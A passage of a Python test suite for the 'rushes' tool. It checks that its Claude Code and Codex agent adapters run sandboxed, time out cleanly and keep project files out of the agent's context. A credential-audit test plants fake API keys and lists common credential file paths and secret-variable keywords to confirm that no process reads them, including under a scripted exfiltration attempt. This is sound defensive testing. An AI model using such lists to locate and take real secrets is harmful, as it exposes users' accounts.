    ``listing`` it first writes its working folder and what is in it there."""
    look = f"open({str(listing)!r}, 'w').write('\\n'.join([os.getcwd(), *sorted(os.listdir())]))\n" if listing else ""
    return (
        f"import os, sys\n{look}open({str(folder / 'stdin.txt')!r}, 'w').write(sys.stdin.read())\n"
        f"open({str(folder / 'argv.txt')!r}, 'w').write(' '.join(sys.argv[1:]))\n"
        f"sys.stdout.buffer.write(open({str(sample)!r}, 'rb').read())\n"
    )


def _fake_claude(bin_dir: Path, body: str, exe_name: str = "claude") -> None:
    bin_dir.mkdir(parents=True, exist_ok=True)
    fake_program(bin_dir, exe_name, body)


def test_claude_adapter_runs_a_fake_cli(tmp_path, monkeypatch):
    from rushes.agent import AgentSession, get_adapter

    _fake_claude(tmp_path / "bin", _answers(tmp_path, FIXTURE))
    monkeypatch.setenv("PATH", f"{tmp_path / 'bin'}{os.pathsep}{os.environ['PATH']}")
    seen = []
    ad = get_adapter("claude-code")
    assert ad.unavailable() is None
    res = ad.run(AgentSession(prompt="count the commands", cwd=tmp_path, max_turns=2), on_event=seen.append)
    assert res.ok and res.text == "The contract lists 15 commands."
    assert res.tool_calls == [{"tool": "rushes_contract", "input": {}}]
    assert [e.kind for e in seen] == [e.kind for e in res.events] and seen[-1].kind == "result"
    assert (tmp_path / "stdin.txt").read_text() == "count the commands"


def test_claude_adapter_failure_and_missing_cli(tmp_path, monkeypatch):
    from rushes.agent import AgentSession, get_adapter

    line = '{"type":"result","subtype":"error_max_turns","is_error":true,"num_turns":2}'
    _fake_claude(tmp_path / "bin", f"import sys\nprint({line!r})\nsys.exit(1)\n")
    monkeypatch.setenv("PATH", f"{tmp_path / 'bin'}{os.pathsep}{os.environ['PATH']}")
    res = get_adapter("claude-code").run(AgentSession(prompt="x" * 2_000_000, cwd=tmp_path))  # never read: broken pipe
    assert not res.ok and "error_max_turns" in res.error
    monkeypatch.setenv("PATH", str(tmp_path / "empty"))
    ad = get_adapter("claude-code")
    assert "claude" in ad.unavailable()
    with pytest.raises(RushesError) as e:
        ad.run(AgentSession(prompt="x", cwd=tmp_path))
    assert e.value.kind == "missing_tool"


# --------------------------------------------------------------------------------------------------- codex adapter
def test_codex_parse_stream_handwritten_sample():
    """Against a HAND-WRITTEN `codex exec --json` sample (event names from the program, not a recorded session)."""
    from rushes.agent.codex import parse_stream

    ev = list(parse_stream(CODEX_FIXTURE.read_text().splitlines()))
    kinds = [e.kind for e in ev]
    assert kinds == ["init", "other", "other", "tool_use", "tool_result", "tool_use", "tool_result", "text", "result"]
    assert ev[0].data["session_id"] == "00000000-0000-4000-8000-000000000003"
    assert ev[3].data == {"id": "item_1", "name": "mcp__rushes__rushes_contract", "tool": "rushes_contract", "input": {}}
    assert ev[4].data["tool_use_id"] == "item_1" and ev[4].data["is_error"] is False and "contract" in ev[4].data["text"]
    assert ev[5].data == {"id": "item_2", "name": "shell", "tool": None, "input": {"command": "bash -lc ls"}}
    assert ev[8].data["subtype"] == "success" and ev[8].data["result"] == "The contract lists 15 commands."
    odd = [
        "",
        '{"type": "item.completed", "item": {"id": "a", "type": "mcp_tool_call", "server": "other", "tool": "t",'
        ' "arguments": "{\\"x\\": 1}", "error": {"message": "boom"}, "status": "failed"}}',
        '{"type": "error", "message": "stream lost"}',
        '{"type": "turn.failed", "error": {"message": "usage limit reached"}}',
        "not json",
        "[1]",
    ]
    ev = list(parse_stream(odd))
    assert [e.kind for e in ev] == ["tool_use", "tool_result", "error", "result", "error", "error"]
    assert ev[0].data["tool"] is None and ev[0].data["input"] == {"x": 1}  # not a Rushes tool; a call seen only completed
    assert ev[1].data == {"tool_use_id": "a", "is_error": True, "text": "boom"}
    from rushes.agent.headless import result

    res = result(ev, 1)
    assert not res.ok and "turn_failed" in res.error and "usage limit reached" in res.error


def test_codex_argv_flags(tmp_path):
    import tomllib

    from rushes.agent import AgentSession
    from rushes.agent.codex import build_argv

    s = AgentSession(prompt="secret prompt text", cwd=tmp_path, max_turns=3, model="some-model")
    argv = build_argv(s, exe="codex")
    assert argv[:3] == ["codex", "exec", "--json"] and argv[-1] == "-"  # the prompt goes on stdin
    assert "secret prompt text" not in argv and "3" not in argv  # codex has no turn limit: nothing pretends to pass one
    for flag in ("--ephemeral", "--ignore-user-config", "--ignore-rules", "--skip-git-repo-check"):
        assert flag in argv
    assert argv[argv.index("--sandbox") + 1] == "read-only" and argv[argv.index("--model") + 1] == "some-model"
    assert "--dangerously-bypass-approvals-and-sandbox" not in argv and "--dangerously-bypass-hook-trust" not in argv
    disabled = [argv[i + 1] for i, a in enumerate(argv) if a == "--disable"]
    assert "shell_tool" in disabled
    over = {}
    for i, a in enumerate(argv):
        if a == "-c":
            key, _, value = argv[i + 1].partition("=")
            over[key] = tomllib.loads(f"v = {value}")["v"]  # every value is valid TOML, as codex parses it
    assert over == {
        "approval_policy": "never",
        "web_search": "disabled",
        "project_doc_max_bytes": 0,
        "mcp_servers.rushes.command": sys.executable,
        "mcp_servers.rushes.args": ["-P", "-m", "rushes", "mcp", "--root", str(tmp_path)],
        "mcp_servers.rushes.default_tools_approval_mode": "approve",
    }  # nothing is injected into the server's environment
    assert "--model" not in build_argv(AgentSession(prompt="x", cwd=tmp_path))


def test_codex_adapter_runs_a_fake_cli(tmp_path, monkeypatch):
    from rushes.agent import AgentSession, get_adapter

    _fake_claude(tmp_path / "bin", _answers(tmp_path, CODEX_FIXTURE), "codex")
    monkeypatch.setenv("PATH", f"{tmp_path / 'bin'}{os.pathsep}{os.environ['PATH']}")
    seen = []
    ad = get_adapter("codex")
    assert ad.unavailable() is None
    res = ad.run(AgentSession(prompt="count the commands", cwd=tmp_path), on_event=seen.append)
    assert res.ok and res.text == "The contract lists 15 commands."
    assert res.tool_calls == [{"tool": "rushes_contract", "input": {}}, {"tool": "shell", "input": {"command": "bash -lc ls"}}]
    assert [e.kind for e in seen] == [e.kind for e in res.events] and seen[-1].kind == "result"
    assert (tmp_path / "stdin.txt").read_text() == "count the commands"
    monkeypatch.setenv("PATH", str(tmp_path / "empty"))
    assert "codex" in ad.unavailable()
    with pytest.raises(RushesError) as e:
        ad.run(AgentSession(prompt="x", cwd=tmp_path))
    assert e.value.kind == "missing_tool" and "codex login" in e.value.fix


@pytest.mark.parametrize(("adapter", "exe", "sample"), HEADLESS)
def test_headless_adapter_timeout_stops_the_agent_group(tmp_path, monkeypatch, adapter, exe, sample):
    import time

    from rushes.agent import AgentSession, get_adapter, procs

    monkeypatch.setattr(procs, "GRACE_S", 1.0)
    # the stand-in ignores SIGTERM and keeps a grandchild: SIGKILL to the group after the grace must end both
    _fake_claude(
        tmp_path / "bin",
        f"{STUBBORN}import time\nsignal.signal(signal.SIGTERM, signal.SIG_IGN)\nstubborn({str(tmp_path / 'gc.pid')!r})\n"
        "sys.stdin.read(1)\ntime.sleep(300)\n",
        exe,
    )
    monkeypatch.setenv("PATH", f"{tmp_path / 'bin'}{os.pathsep}{os.environ['PATH']}")
    limit = 8 if os.name == "nt" else 1.5  # both Pythons must have begun by then: on a busy Windows that takes seconds
    t0 = time.monotonic()
    res = get_adapter(adapter).run(AgentSession(prompt="x", cwd=tmp_path, timeout_s=limit))
    assert time.monotonic() - t0 < limit + 13.5
    assert not res.ok and f"did not finish within {limit} s" in res.error
    gpid = int((tmp_path / "gc.pid").read_text())
    assert _gone(gpid), "the agent's grandchild survived"
    assert procs.live() == []


@needs_mcp
def test_fake_agent_honours_timeout(tmp_path):
    import time

    from rushes.agent import AgentSession
    from rushes.agent.fake import FakeAgent

    hang = [sys.executable, "-c", "import time; time.sleep(60)"]  # a server that never answers initialize
    t0 = time.monotonic()
    res = FakeAgent([("rushes_contract", {})], server_command=hang).run(AgentSession(prompt="", cwd=tmp_path, timeout_s=2))
    assert time.monotonic() - t0 < 20
    assert not res.ok and "did not finish within 2 s" in res.error


@pytest.mark.parametrize(("adapter", "exe", "sample"), HEADLESS)
def test_headless_adapter_runs_in_a_fresh_empty_folder(tmp_path, monkeypatch, adapter, exe, sample):
    """The agent's working folder is a new empty folder outside the take, so nothing in the take loads as project
    context (CLAUDE.md, AGENTS.md, .claude/, .codex/); the take is passed to `rushes mcp --root` explicitly. The folder
    is removed afterwards."""
    from rushes.agent import AgentSession, get_adapter

    take = tmp_path / "take"
    take.mkdir()
    (take / "CLAUDE.md").write_text("canary")
    (take / "AGENTS.md").write_text("canary")
    rec = tmp_path / "rec"
    _fake_claude(tmp_path / "bin", _answers(tmp_path, sample, rec), exe)
    monkeypatch.setenv("PATH", f"{tmp_path / 'bin'}{os.pathsep}{os.environ['PATH']}")
    res = get_adapter(adapter).run(AgentSession(prompt="x", cwd=take))
    assert res.ok, res.error
    lines = rec.read_text().splitlines()
    cwd = Path(lines[0])
    assert lines[1:] == []  # empty
    assert not cwd.is_relative_to(take) and not take.is_relative_to(cwd)
    assert not cwd.exists()  # cleaned up


def test_get_adapter_selection(monkeypatch):
    from rushes.agent import get_adapter

    assert get_adapter("fake").name == "fake"
    assert get_adapter("codex").name == "codex"
    monkeypatch.setenv("RUSHES_AGENT", "fake")
    assert get_adapter().name == "fake"
    monkeypatch.delenv("RUSHES_AGENT")
    assert get_adapter().name == "claude-code"
    with pytest.raises(RushesError) as e:
        get_adapter("nope")
    assert e.value.kind == "usage"


def test_core_imports_no_vendor_or_sdk_code():
    code = "import sys, rushes.cli, rushes.pipeline, rushes.agent; print([m for m in sys.modules if m == 'mcp' or m.startswith(('mcp.', 'rushes.agent.claude_code', 'rushes.agent.codex', 'rushes.agent.headless', 'rushes.agent.fake', 'rushes.agent.mcp_server'))])"
    out = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, check=True).stdout
    assert out.strip() == "[]"


# ------------------------------------------------------------------------------------------------ parity (e2e)
def _normalised_tree(root: Path, subs: dict[str, str]) -> dict[str, bytes]:
    """Every file under a run folder, with absolute paths and run timestamps replaced (see _normalise)."""
    # .lock (the run lock, holding the holder's pid) is left out: the sample-run fixture does not copy it
    return {str(p.relative_to(root)): _normalise(p, subs) for p in sorted(root.rglob("*")) if p.is_file() and p.name != ".lock"}


def _normalise(p: Path, subs: dict[str, str]) -> bytes:
    b = p.read_bytes()
    if p.suffix == ".wav" and b[36:40] == b"fact":
        # libsndfile writes a PEAK chunk with the write time in float WAVs; zero the timestamp (and nothing else)
        i = b.find(b"PEAK", 0, 200)
        if i >= 0:
            b = b[: i + 12] + b"\0\0\0\0" + b[i + 16 :]
    if p.suffix in (".json", ".txt", ".srt", ".vtt", ".filter", ".md", ".ndjson", ".fp", ".html"):
        t = b.decode()
        for a, z in subs.items():
            slashes = a.replace("\\", "/")  # below: a Windows path as nested JSON, JSON and an ffmpeg filter write it
            forms = (json.dumps(json.dumps(a)[1:-1])[1:-1], json.dumps(a)[1:-1], slashes.replace(":", "\\:"), slashes, a)
            for form in forms:
                t = t.replace(form, z)
        if p.name == "events.ndjson":
            # the progress event stream (D1): same events in the same order; clocks, the run id and time-throttled
            # progress events left out, as are waits (what a stage waited on depends on which sibling finished first)
            evs = [json.loads(line) for line in t.splitlines() if line.strip()]
            keep = [
                {k: v for k, v in e.items() if k not in ("t", "secs", "eta_s", "fps", "run", "seq")}
                for e in evs
                if e.get("type") not in ("progress", "waiting")  # waits depend on timing
            ]
            # stages run concurrently (ADR 0020): the same events, in any interleaving
            t = "\n".join(sorted(json.dumps(e, sort_keys=True) for e in keep))
        if p.name == "schedule.json":
            sch = json.loads(t)
            for s in sch.get("stages", {}).values():
                s.pop("start", None)
                s.pop("end", None)
            if plan := sch.get("plan"):
                # the plan holds measured and expected seconds, and what follows from them; which devices, lanes and
                # dependencies it was made of is the same in both runs
                steps = {n: {k: s[k] for k in ("devices", "lane", "waits_for")} for n, s in plan["steps"].items()}
                sch["plan"] = {"steps": steps, "devices": [d["id"] for d in plan["devices"]], "mesh": plan["mesh"]}
            t = json.dumps(sch, sort_keys=True)
        if p.name == "state.json":
            # run times are not results: drop the clock (created, at, secs) and each file's id ([size, mtime]; the size
            # of a JSON file holds the length of the absolute run folder; every file's content is compared anyway)
            st_ = json.loads(t)
            st_.pop("created", None)
            for s in [*st_.get("stages", {}).values(), *st_.get("history", [])]:
                for k in ("at", "secs", "peak_rss_mb"):
                    s.pop(k, None)
            for f in st_.get("files", {}).values():
                f.pop("id", None)
            # concurrent stages finish in any order
            st_["history"] = sorted(st_.get("history", []), key=lambda h: json.dumps(h, sort_keys=True))
            if "notes" in st_:
                st_["notes"] = sorted(st_["notes"])
            t = json.dumps(st_, sort_keys=True)
        if p.name == "manifest.json" and ".stages" in p.parts:
            # an earlier result kept for undo: its files are compared themselves, and some of them name the run folder
            row = json.loads(t)
            row.pop("secs", None)
            row["files"] = sorted(f["path"] for f in row["files"])
            t = json.dumps(row, sort_keys=True)
        if p.name == "history.json":
            # each turn (#42) names its run id and when it ended: identity and clock of the run, not results
            hist = json.loads(t)
            for turn in hist.get("turns", []) if isinstance(hist, dict) else []:
                turn.pop("run", None)
                turn.pop("at", None)
                for out in turn.get("outputs", []):  # stamp = [size, mtime]: a file id, like state.json's; content is compared
                    if isinstance(out, dict):
                        out.pop("stamp", None)
            t = json.dumps(hist, sort_keys=True)
        if p.name == "thumbnails.json":
            # the stage's phase timings (pick/score/cutout/render seconds) are wall-clock observations, like utilization
            th = json.loads(t)
            th.pop("timings", None)
            th["steps"] = sorted(th.get("steps", {}))  # which steps ran; their seconds are observations too
            t = json.dumps(th, sort_keys=True)
        if p.name == "utilization.json":
            # Validate each observation before comparing only the stable parts of both reports.
            util = read_artifact(p, "utilization")
            assert "schema" in util
            for row in util["stages"].values():
                for key in (
                    "duration_s",
                    "samples",
                    "cpu_busy_cores",
                    "cpu_busy_cores_steady",
                    "gpu_busy_pct",
                    "gpu_busy_pct_steady",
                    "remote_gpu_busy_pct",
                    "remote_gpu_busy_pct_steady",
                ):
                    if key in row:
                        row[key] = None
            t = json.dumps(util, sort_keys=True)
        b = t.encode()
    return b


def test_utilization_parity(tmp_path):
    from rushes.utilization import aggregate

    path = tmp_path / "work" / "utilization.json"
    path.parent.mkdir()

    def compare(samples, end, stage="render", cores=4, interval=1):
        stages = aggregate(samples, {stage: (0, end)}, cores)
        write_artifact(path, "utilization", {"interval_s": interval, "allotted_cores": cores, "stages": stages})
        return _normalised_tree(tmp_path, {})

    idle = compare([], 0.1)
    sample = {"t": 1, "cpu_busy_cores": 4, "gpu_busy_pct": {"gpu": 98}, "remote_gpu_busy_pct": {"render": {"gpu": 90}}}
    assert compare([sample], 5) == idle
    assert compare([], 0.1, stage="plan") != idle
    assert compare([], 0.1, cores=8) != idle
    assert compare([], 0.1, interval=2) != idle
    doc = json.loads(path.read_text())
    doc["interval_s"] = 1
    del doc["stages"]["render"]["gpu_busy_pct"]
    path.write_text(json.dumps(doc))
    assert _normalised_tree(tmp_path, {}) != idle
    doc["stages"]["render"]["samples"] = -1
    path.write_text(json.dumps(doc))
    with pytest.raises(RushesError, match="samples"):
        _normalised_tree(tmp_path, {})


def _places(a, b, at=""):
    """Each place where two JSON documents differ, with both values."""
    if isinstance(a, dict) and isinstance(b, dict):
        for k in sorted({*a, *b}, key=str):
            yield from _places(a.get(k), b.get(k), f"{at}.{k}")
    elif isinstance(a, list) and isinstance(b, list) and len(a) == len(b):
        for i, (x, y) in enumerate(zip(a, b)):
            yield from _places(x, y, f"{at}[{i}]")
    elif a != b:
        yield f"{at}: {str(a)[:160]} != {str(b)[:160]}"


@needs_mcp
@pytest.mark.e2e
@pytest.mark.skipif(not has_ffmpeg(), reason="needs ffmpeg")
def test_fake_agent_matches_headless_run(sample_run, tmp_path):
    """The fake agent drives the sample take through the MCP tools; every file equals the headless `rushes run`,
    beside the note that an agent started the project."""
    from rushes.agent.fake import FakeAgent
    from rushes.audio import soundpack

    soundpack.materialise()  # sample_run sets a fresh cache after the autouse fixtures
    base = tmp_path / "agent"
    take = base / "take"  # same folder name as the headless run's take: the title comes from it
    take.mkdir(parents=True)
    for f in ("take.mp4", "transcript.json"):
        shutil.copy2(sample_run.take / f, take / f)
    sets = [SAMPLE_ARGS[i + 1] for i, a in enumerate(SAMPLE_ARGS) if a == "--set"]
    args = {"take": str(take), "profile": "talking-head", "hardware": "cpu", "set": sets, "out": str(base / "out")}
    from .test_mcp_guides import edit_reads

    # Both runs must use the same checkout even when the interpreter has another editable install.
    res = FakeAgent([*edit_reads(), ("rushes_run", args)], pass_env=["PYTHONPATH"]).run_session(cwd=base)
    assert res.ok, res.error
    *guides, env = [e.data["envelope"] for e in res.events if e.kind == "tool_result"]
    assert all(g["ok"] for g in guides) and "rushes" in guides[0]["data"]["skills"]
    assert env["ok"] and env["data"]["stages"] == sample_run.envelope["data"]["stages"]

    head = Path(sample_run.envelope["data"]["outdir"]).parent  # where the session's run was made (files name it)
    agent = base
    a = _normalised_tree(sample_run.out, {str(head): "<ROOT>"})
    b = _normalised_tree(base / "out", {str(agent): "<ROOT>"})
    assert json.loads(b.pop("project.json"))["started_by"] == "agent"
    assert a.keys() == b.keys(), sorted(set(a) ^ set(b))
    differ = [k for k in a if a[k] != b[k]]
    first = next(iter(differ), None)
    detail = ""
    if first:
        la, lb = a[first].splitlines(), b[first].splitlines()
        detail = next(
            (f"{x[:300]!r} != {y[:300]!r}" for x, y in zip(la, lb) if x != y), f"{len(a[first])} vs {len(b[first])} bytes"
        )
        with contextlib.suppress(ValueError):
            detail = "; ".join(itertools.islice(_places(json.loads(a[first]), json.loads(b[first])), 12))
    assert not differ, f"{first}: {detail}\n{differ}"


# ------------------------------------------------------------------------------------------------- credentials
CRED_ENV = {
    "ANTHROPIC_API_KEY": "sk-test-not-real",
    "ANTHROPIC_AUTH_TOKEN": "not-real",
    "CLAUDE_CODE_OAUTH_TOKEN": "not-real",
    "OPENAI_API_KEY": "not-real",
    "CODEX_API_KEY": "not-real",
    "GEMINI_API_KEY": "not-real",
    "GITHUB_TOKEN": "not-real",
    "AWS_SECRET_ACCESS_KEY": "not-real",
}
CRED_FILES = [
    ".claude/.credentials.json",
    ".claude.json",
    ".codex/auth.json",
    ".config/anthropic/credentials.json",
    ".config/gcloud/application_default_credentials.json",
    ".aws/credentials",
    ".netrc",
    ".git-credentials",
    ".gemini/oauth_creds.json",
]
_CREDENTIAL_WORDS = ("TOKEN", "SECRET", "API_KEY", "APIKEY", "PASSWORD", "CREDENTIAL", "OAUTH", "AUTH")

AUDIT = """
import os, sys
_fd = os.open(os.environ["RUSHES_TEST_AUDIT_LOG"], os.O_WRONLY | os.O_APPEND | os.O_CREAT, 0o600)
_run = "-" + os.urandom(8).hex()  # Windows soon gives the number of an ended process to a new one
def _log(kind, what):
    os.write(_fd, (str(os.getpid()) + _run + "\\t" + kind + "\\t" + str(what).replace("\\n", " ") + "\\n").encode("utf-8", "replace"))
class _Recorded(type(os.environ)):
    def __getitem__(self, key):
        _log("env", key)
        return super().__getitem__(key)
os.environ.__class__ = _Recorded
def _hook(event, args):
    if event == "open" and args and isinstance(args[0], (str, bytes, os.PathLike)):
        _log("open", os.fsdecode(args[0]))
sys.addaudithook(_hook)
"""


def _credential_env(key: str) -> bool:
    return key in CRED_ENV or (not key.startswith("RUSHES_") and any(w in key.upper() for w in _CREDENTIAL_WORDS))


# A stand-in for the `claude` program (stdlib only, run with `python -I` so the audit hook never loads in it: it is
# not Rushes code). Like the real CLI it records nothing about logins; it reads its prompt, starts the MCP server from
# the --mcp-config it was given with its FULL environment, makes one tool call over JSON-RPC and prints stream-json.
STAND_IN = r"""
import json, os, subprocess, sys
here = os.path.dirname(os.path.abspath(__file__))
open(os.path.join(here, "argv.json"), "w").write(json.dumps(sys.argv[1:]))
prompt = sys.stdin.read()
codex = sys.argv[1] == "exec"
if codex:  # -c mcp_servers.rushes.command=<TOML> -c mcp_servers.rushes.args=<TOML>; the adapter writes JSON-compatible TOML
    over = dict(a.split("=", 1) for a in sys.argv[2:] if a.startswith("mcp_servers.rushes."))
    cfg = {"command": json.loads(over["mcp_servers.rushes.command"]), "args": json.loads(over["mcp_servers.rushes.args"])}
else:
    cfg = json.loads(sys.argv[sys.argv.index("--mcp-config") + 1])["mcpServers"]["rushes"]
srv = subprocess.Popen([cfg["command"], *cfg["args"]], stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True,
                       env=dict(os.environ), cwd=os.getcwd())
def send(m):
    srv.stdin.write(json.dumps(m) + "\n"); srv.stdin.flush()
def answer(i):
    for line in srv.stdout:
        m = json.loads(line)
        if m.get("id") == i:
            return m
    raise SystemExit("server closed")
send({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18",
      "capabilities": {}, "clientInfo": {"name": "stand-in", "version": "0"}}})
answer(1)
send({"jsonrpc": "2.0", "method": "notifications/initialized"})
send({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "rushes_contract", "arguments": {}}})
res = answer(2)["result"]
srv.stdin.close(); srv.wait(30)
text = "".join(c.get("text", "") for c in res.get("content", []))
sid = "00000000-0000-4000-8000-000000000002"
item = {"id": "item_1", "type": "mcp_tool_call", "server": "rushes", "tool": "rushes_contract", "arguments": {}}
done = {"result": {"content": [{"type": "text", "text": text}]}, "error": None,
        "status": "failed" if res.get("isError") else "completed"}
codex_lines = [
    {"type": "thread.started", "thread_id": sid},
    {"type": "item.started", "item": {**item, "status": "in_progress"}},
    {"type": "item.completed", "item": {**item, **done}},
    {"type": "item.completed", "item": {"id": "item_2", "type": "agent_message", "text": f"prompt {len(prompt)} chars"}},
    {"type": "turn.completed", "usage": {}},
]
for m in codex_lines if codex else [
    {"type": "system", "subtype": "init", "session_id": sid, "tools": ["mcp__rushes__rushes_contract"],
     "mcp_servers": [{"name": "rushes", "status": "connected"}], "model": "stand-in"},
    {"type": "assistant", "message": {"role": "assistant", "content": [
        {"type": "tool_use", "id": "toolu_1", "name": "mcp__rushes__rushes_contract", "input": {}}]}},
    {"type": "user", "message": {"role": "user", "content": [
        {"type": "tool_result", "tool_use_id": "toolu_1", "content": [{"type": "text", "text": text}],
         "is_error": bool(res.get("isError"))}]}},
    {"type": "result", "subtype": "success" if not res.get("isError") else "error_during_execution",
     "is_error": bool(res.get("isError")), "num_turns": 2, "result": f"prompt {len(prompt)} chars"},
]:
    print(json.dumps(m), flush=True)
"""


@needs_mcp
def test_no_credential_read(tmp_path):
    """A fake HOME holds planted agent credentials and the environment carries credential variables. The fake agent
    session (its MCP server and every `rushes` child), the Claude Code and Codex adapters with a stand-in `claude` /
    `codex` that starts the MCP server itself (full environment) and makes a tool call, and the LLM exfiltration attack
    all run under an audit
    hook that records every opened path and every environment read in Rushes processes: nothing touches a credential."""
    home = tmp_path / "home"
    for rel in CRED_FILES:
        (home / rel).parent.mkdir(parents=True, exist_ok=True)
        (home / rel).write_text('{"token": "not-real"}')
    audit_dir = tmp_path / "audit"
    audit_dir.mkdir()
    (audit_dir / "sitecustomize.py").write_text(AUDIT)
    log = tmp_path / "audit.log"
    take = tmp_path / "take"
    take.mkdir()
    shutil.copy(Path(__file__).resolve().parents[1] / "examples" / "sample-take" / "transcript.json", take)
    (take / "_rushes" / "talking-head" / "out").mkdir(parents=True)
    (take / "_rushes" / "talking-head" / "out" / "qa.json").write_text(json.dumps({"pass": True, "failed": [], "gates": {}}))
    work = take / "_rushes" / "talking-head" / "work"
    work.mkdir()
    write_artifact(work / "sentences.json", "sentences", [{"id": 0, "t0": 0.0, "t1": 1.0, "text": "a clean line"}])
    calls = [
        ["rushes_contract", {}],
        ["rushes_stages", {}],
        ["rushes_profile_show", {"name": "talking-head"}],
        ["rushes_profile_validate", {"name": "talking-head"}],
        ["rushes_status", {"take": str(take)}],
        ["rushes_qa_result", {"take": str(take)}],
    ]
    # PYTHONPATH carries the audit hook into the fake's MCP server: test-only, via the fake script's pass_env
    script = tmp_path / "script.json"
    script.write_text(json.dumps({"calls": calls, "pass_env": ["PYTHONPATH", "RUSHES_TEST_AUDIT_LOG"]}))
    attack = tmp_path / "attack.json"
    attack.write_text(json.dumps({"calls": [["rushes_run", {"take": str(take), "set": LLM_ATTACK}]], "pass_env": ["PYTHONPATH"]}))
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    (bin_dir / "stand_in.py").write_text(STAND_IN)
    for exe in ("claude", "codex"):
        run = [sys.executable, "-I", str(bin_dir / "stand_in.py")]
        _fake_claude(bin_dir, f"import subprocess, sys\nsys.exit(subprocess.run([*{run!r}, *sys.argv[1:]]).returncode)\n", exe)
    env = {
        **os.environ,
        **CRED_ENV,
        "HOME": str(home),
        "PATH": f"{bin_dir}{os.pathsep}{os.environ['PATH']}",
        "PYTHONPATH": os.pathsep.join([str(audit_dir), str(SRC)]),
        "RUSHES_TEST_AUDIT_LOG": str(log),
    }

    def agent(adapter: str, *extra: str) -> dict:
        r = subprocess.run(
            [sys.executable, "-m", "rushes", "agent", "--adapter", adapter, "--prompt", "check", *extra, "--json"],
            cwd=tmp_path,
            env=env,
            capture_output=True,
            text=True,
            timeout=300,
        )
        out = json.loads(r.stdout)
        out["stderr"] = r.stderr[-2000:]
        return out

    out = agent("fake", "--script", str(script))
    assert out["ok"], (out["error"], out["stderr"])
    assert [c["tool"] for c in out["data"]["tool_calls"]] == [c[0] for c in calls]

    out = agent("claude-code")
    assert out["ok"], (out["error"], out["stderr"])
    res = [e for e in out["data"]["events"] if e["kind"] == "tool_result"]
    assert len(res) == 1 and not res[0]["is_error"] and json.loads(res[0]["text"])["command"] == "contract"
    argv = json.loads((bin_dir / "argv.json").read_text())
    assert argv[argv.index("--setting-sources") + 1] == "user"
    assert argv[argv.index("--tools") + 1] == ""
    assert argv[argv.index("--allowedTools") + 1] == "mcp__rushes" and "--strict-mcp-config" in argv
    srv = json.loads(argv[argv.index("--mcp-config") + 1])["mcpServers"]["rushes"]
    assert srv["args"][-2:] == ["--root", str(tmp_path)]

    out = agent("codex")
    assert out["ok"], (out["error"], out["stderr"])
    res = [e for e in out["data"]["events"] if e["kind"] == "tool_result"]
    assert len(res) == 1 and not res[0]["is_error"] and json.loads(res[0]["text"])["command"] == "contract"
    argv = json.loads((bin_dir / "argv.json").read_text())
    assert argv[0] == "exec" and "--ignore-user-config" in argv and argv[argv.index("--sandbox") + 1] == "read-only"

    n_before = len(log.read_text().splitlines())
    out = agent("fake", "--script", str(attack))
    assert not out["ok"]
    bad = next(e for e in out["data"]["events"] if e["kind"] == "tool_result")
    assert (
        bad["is_error"] and bad["envelope"]["error"]["kind"] == "usage" and "llm.provider" in bad["envelope"]["error"]["message"]
    )
    attack_rows = [line.split("\t", 2) for line in log.read_text().splitlines()[n_before:]]
    # the refused call started no `rushes` child: only the agent command and its MCP server were audited
    assert len({pid for pid, _, _ in attack_rows}) <= 2

    rows = [line.split("\t", 2) for line in log.read_text().splitlines()]
    assert {k for _, k, _ in rows} == {"env", "open"}  # the hook ran
    # audited: four `rushes agent` processes, four MCP servers (two started by the stand-in `claude` and `codex` with
    # the full environment) and one `rushes` child per tool call (six scripted + one from each stand-in)
    assert len({pid for pid, _, _ in rows}) >= 4 + 4 + len(calls) + 2
    rows = [(k, v) for _, k, v in rows]
    env_reads = sorted({v for k, v in rows if k == "env" and _credential_env(v)})
    assert env_reads == [], env_reads
    cred_paths = [str(home / rel) for rel in CRED_FILES]
    opened = sorted({v for k, v in rows if k == "open" and any(v.startswith(c) for c in cred_paths)})
    assert opened == [], opened


def test_agent_code_names_no_credential():
    """Static: the agent package never names a credential variable or a credential file."""
    pkg = SRC / "rushes" / "agent"
    text = "\n".join(p.read_text() for p in sorted(pkg.rglob("*.py")))
    for word in [*CRED_ENV, ".credentials", "auth.json", ".netrc", "apiKeyHelper", "oauth", "OAUTH"]:
        assert word not in text, word


# --- fix round 3 -------------------------------------------------------------------------------------------------

SLEEPY_PLUGIN = """#!{py}
import os, subprocess, sys, time
sys.stdin.readline()
g = subprocess.Popen(["sleep", "300"])
open({pidfile!r}, "w").write(f"{{os.getpid()}} {{g.pid}}")
time.sleep(300)
"""


@pytest.mark.skipif(not has_ffmpeg(), reason="needs ffmpeg")
@pytest.mark.skipif(not sys.platform.startswith("linux"), reason="PR_SET_PDEATHSIG is Linux only")
@pytest.mark.parametrize("how", ["cancel", "kill"])
def test_plugin_engines_die_with_a_cancelled_tool_call(tmp_path, monkeypatch, sample_take, how):
    """Plugin engines run in their own session; cancelling (or SIGKILLing) the tool child must still take them down."""
    import signal
    import threading
    import time

    from rushes.agent import procs
    from rushes.agent.tools import call_tool

    home = tmp_path / "home"
    user = home / ".config" / "rushes" / "profiles"
    user.mkdir(parents=True)
    (user / "plug.toml").write_text('extends = "talking-head"\n[plugins]\nallow = ["face/sleepy"]\n')
    bindir = tmp_path / "bin"
    bindir.mkdir()
    pidfile = tmp_path / "plugin.pids"
    exe = bindir / "rushes-engine-sleepy"
    exe.write_text(SLEEPY_PLUGIN.format(py=sys.executable, pidfile=str(pidfile)))
    exe.chmod(0o755)
    set_home(monkeypatch, home)
    monkeypatch.setenv("PATH", f"{bindir}{os.pathsep}{os.environ['PATH']}")
    started: list = []
    out: list = []
    args = {"take": sample_take.name, "profile": "plug", "to": "analyze"}
    t = threading.Thread(
        target=lambda: out.append(call_tool("rushes_run", args, root=sample_take.parent, on_start=started.append))
    )
    t.start()
    end = time.monotonic() + 120
    while not (pidfile.exists() and pidfile.read_text().strip()) and time.monotonic() < end and t.is_alive():
        time.sleep(0.1)
    assert pidfile.exists(), f"the stand-in plugin never started: {out}"
    plugin, grandchild = (int(x) for x in pidfile.read_text().split())
    if how == "cancel":
        procs.stop_group(started[0], grace=5.0)  # what `rushes mcp` does when the client cancels the call
    else:
        os.killpg(started[0].pid, signal.SIGKILL)  # no handler runs: PDEATHSIG alone must take the plugin down
    t.join(30)
    assert not t.is_alive()
